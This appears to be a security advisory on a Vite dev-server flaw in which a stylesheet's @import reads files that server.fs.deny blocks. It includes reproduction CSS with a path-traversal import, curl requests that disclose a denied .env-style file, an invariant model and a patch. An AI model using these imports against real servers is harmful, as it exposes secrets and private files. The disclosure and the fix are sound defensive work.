# A CSS `@import` escapes Vite's `server.fs.deny`

Vite checks every module it serves against `server.fs.allow`/`deny`, but not the files a stylesheet imports: postcss-import reads them with a bare `fs.readFile`. A sheet the dev server is allowed to serve can therefore inline — and disclose — a file that is denied when requested directly.

## The bug

`isFileLoadingAllowed` gates the entry module (`loadAndTransform`, the static middleware, and the transform pre-check). The `@import` resolver hands the target to postcss-import, whose `load` hook is a plain read:

```js
async load(id) {
  const code = await fs.promises.readFile(id, 'utf-8')
```

Measured against `vite@8.4.2` with the app's own config (`node …/vite/bin/vite.js dev --port 5190`), a stylesheet that imports a Vite-denied file:

```console
$ cat src/zz/imp-deny.css
@import "./.env.css";
.via-deny{color:blue}

$ curl -s -o /dev/null -w '%{http_code}\n' --path-as-is \
    'http://localhost:5190/@fs/<root>/src/zz/.env.css'
403                                  # denied on its own (fs.deny ".env.*")

$ curl -s -H 'Accept: text/css' http://localhost:5190/src/zz/imp-deny.css
/*ENVCSS_SECRET*/
.via-deny{color:blue}                # 200, the denied file's contents are inlined
```

The same works for files outside `server.fs.allow` entirely:

```console
$ cat src/zz/imp-rel2.css
@import "../../../../../vcanary/a.css";

$ curl -s -H 'Accept: text/css' http://localhost:5190/src/zz/imp-rel2.css
/*CANARY_CSS*/.x{color:red}.via-rel-out{color:blue}

$ curl -s -o /dev/null -w '%{http_code}\n' http://localhost:5190/@fs/private/tmp/vcanary/a.css
403                                  # same file, requested directly
```

Reproduced identically on the repo's own `pnpm exec vp dev`. Scope is one hop of indirection (a stylesheet must import the file), but the boundary is real: "denied" means "the browser cannot read it", and here the browser reads it through the sheet.

## The model

Every file Vite serves must pass the same guard, whether it was requested or imported. The invariant: an imported file is as allowed as a requested one.

```ts
let tested = false;
let direct = "";
let imported = "";

export function request(file: "allowed" | "denied"): void {
  if (tested) return;
  // the entry stylesheet is checked against server.fs, its @import targets are not
  direct = file === "allowed" ? "200" : "403";
  imported = "200";
  tested = true;
}

export function importsObeyTheSameGuard(): boolean {
  return !tested || imported === direct;
}
```

## What TLA-ts found

```text
Error: Invariant importsObeyTheSameGuard is violated.

State 1: <Initial predicate>
/\ tested = FALSE
/\ direct = ""
/\ imported = ""

State 2: <request("denied")>
/\ tested = TRUE
/\ direct = "403"
/\ imported = "200"
```

## The fix

Ask the same guard before reading an imported file:

```diff
--- a/packages/vite/src/node/plugins/css.ts
+++ b/packages/vite/src/node/plugins/css.ts
@@ -1,3 +1,6 @@
     async load(id) {
+      if (!isFileLoadingAllowed(config, id)) {
+        throw new Error(`The file ${id} is not allowed to be loaded`)
+      }
       const code = await fs.promises.readFile(id, 'utf-8');
     },
```
